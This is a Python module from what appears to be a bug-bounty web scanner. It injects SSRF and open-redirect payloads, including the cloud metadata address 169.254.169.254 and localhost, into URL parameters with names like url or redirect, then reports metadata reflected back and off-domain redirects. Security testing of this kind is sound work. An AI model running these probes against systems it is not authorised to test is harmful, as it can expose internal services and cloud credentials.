"""
steps/ssrf_probe.py — Specialized SSRF / Open Redirect Analyzer

Scans known parameterized endpoints for SSRF & Open Redirects:
1. Replaces suspicious parameters (?url=, ?redirect=, etc.) with Burp Collaborator / localhost payloads.
2. Checks for Cloud Metadata Endpoints (169.254.169.254).
3. Verifies open redirects if location headers redirect out of domain.
"""

import asyncio
from typing import Dict, List, Tuple
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

import aiohttp

try:
    from core.bugbounty.web.scanner.steps.deep import register_step, _SAFE_HEADERS as _PROJECT_HEADERS
    from core.bugbounty.web.scanner.plugin_registry import PLUGIN_REGISTRY
    _SAFE_HEADERS = dict(_PROJECT_HEADERS)
except ImportError:
    _SAFE_HEADERS = {"User-Agent": "Mozilla/5.0"}
    PLUGIN_REGISTRY = None
    def register_step(name):
        def decorator(func): return func
        return decorator

if PLUGIN_REGISTRY:
    PLUGIN_REGISTRY.register_ui_tab(
        tab_id="ssrf_probe",
        name="SSRF / Redirects",
        icon="🎯",
        color="red",
        render_js='''
        const sev=(it.severity||'info').toLowerCase();
        const sc=(sev==='critical'||sev==='high')?'sev-critical-b sev-high-b':(sev==='medium'?'sev-medium-b':'sev-info-b');
        return `<div class="finding-card sev-${sev}">
          <div style="display:flex;justify-content:space-between;align-items:center;margin-bottom:0.45rem;">
            <div style="font-family:'Space Mono',monospace;font-size:0.78rem;font-weight:800;color:white;">🎯 ${it.vuln_type}</div>
            <span class="sev-badge ${sc}">${sev.toUpperCase()}</span>
          </div>
          <div style="font-size:0.7rem;color:var(--text-secondary);margin-bottom:0.4rem;"><strong style="color:var(--primary-color);">URL:</strong> <code>${it.url}</code></div>
          <div style="font-size:0.75rem;color:white;font-weight:600;margin-bottom:0.4rem;">${it.description}</div>
          <div style="font-size:0.65rem;color:var(--warning-color);"><strong style="color:#06b6d4;">Injected Param:</strong> <code>${it.param}</code> => <code>${it.payload}</code></div>
        </div>`;
        '''
    )

SUSPICIOUS_PARAMS = [
    "url", "redirect", "redirect_uri", "next", "destination", "dest",
    "uri", "path", "continue", "window", "site", "html", "val", "link",
    "page", "file", "folder", "root", "doc"
]

PAYLOADS = [
    # Blind / OOB SSRF Target (Modify to your collaborator payload)
    "http://127.0.0.1",
    "http://169.254.169.254/latest/meta-data/",
    "http://[::]:80/",
    "http://0.0.0.0:80/",
    "https://example.com"
]

def _inject_payload(url: str, param: str, payload: str) -> str:
    parsed = urlparse(url)
    qs = parse_qs(parsed.query)
    qs[param] = [payload]
    return urlunparse(parsed._replace(query=urlencode(qs, doseq=True)))

async def _probe_ssrf(session: aiohttp.ClientSession, url: str) -> List[Dict]:
    findings = []
    
    parsed = urlparse(url)
    if not parsed.query:
        return findings

    qs = parse_qs(parsed.query)
    target_params = [p for p in qs if any(s_p in p.lower() for s_p in SUSPICIOUS_PARAMS)]
    
    if not target_params:
        return findings

    for param in target_params:
        for payload in PAYLOADS:
            probe_url = _inject_payload(url, param, payload)
            try:
                # Do not follow redirects to see if it causes an open redirect
                async with session.get(probe_url, headers=_SAFE_HEADERS, ssl=False, timeout=5, allow_redirects=False) as resp:
                    
                    # 1. Open Redirect
                    loc = resp.headers.get("Location", "")
                    if resp.status in (301, 302, 303, 307, 308) and "example.com" in loc:
                        findings.append({
                            "vuln_type": "Open Redirect",
                            "severity": "medium",
                            "url": url,
                            "description": "Endpoint redirected to external domain.",
                            "param": param,
                            "payload": payload
                        })
                        break # Found one open redirect, break for payload
                        
                    # 2. AWS Meta-Data Reflection
                    body = await resp.text()
                    if "ami-id" in body or "instance-id" in body:
                        findings.append({
                            "vuln_type": "SSRF (AWS Meta-Data)",
                            "severity": "critical",
                            "url": url,
                            "description": "Endpoint successfully fetched and reflected AWS Metadata (169.254.169.254).",
                            "param": param,
                            "payload": payload
                        })
                        
            except Exception:
                pass

    return findings

@register_step("ssrf_probe")
async def step_ssrf_probe(ctx, batch: List[str], tm) -> None:
    http_eps = [u for u in batch if u.startswith("http")]
    if not http_eps:
        return

    tm.append_log(ctx.target_id, f"[ssrf] Analyzing {len(http_eps)} endpoints via param injection")
    
    all_findings = []
    connector = aiohttp.TCPConnector(ssl=False, limit=20)
    async with aiohttp.ClientSession(connector=connector) as session:
        for i in range(0, len(http_eps), 50):
            chunk = http_eps[i:i+50]
            tasks = [_probe_ssrf(session, url) for url in chunk]
            results = await asyncio.gather(*tasks, return_exceptions=True)
            for r in results:
                if isinstance(r, list):
                    all_findings.extend(r)

    sev_count = {}
    for f in all_findings:
        sev = f["severity"]
        sev_count[sev] = sev_count.get(sev, 0) + 1
        
        title = f"Injection: {f['vuln_type']}"
        details = f"{f['url']} | Param: {f['param']}={f['payload']} | {f['description']}"
        tm.add_finding(ctx.target_id, sev, title, details)
        
    if hasattr(tm, 'add_plugin_data'):
        tm.add_plugin_data(ctx.target_id, "ssrf_probe", all_findings)

    summary = " | ".join(f"{k}:{v}" for k, v in sorted(sev_count.items())) or "none"
    tm.append_log(ctx.target_id, f"[ssrf] Done — {len(all_findings)} findings ({summary})")
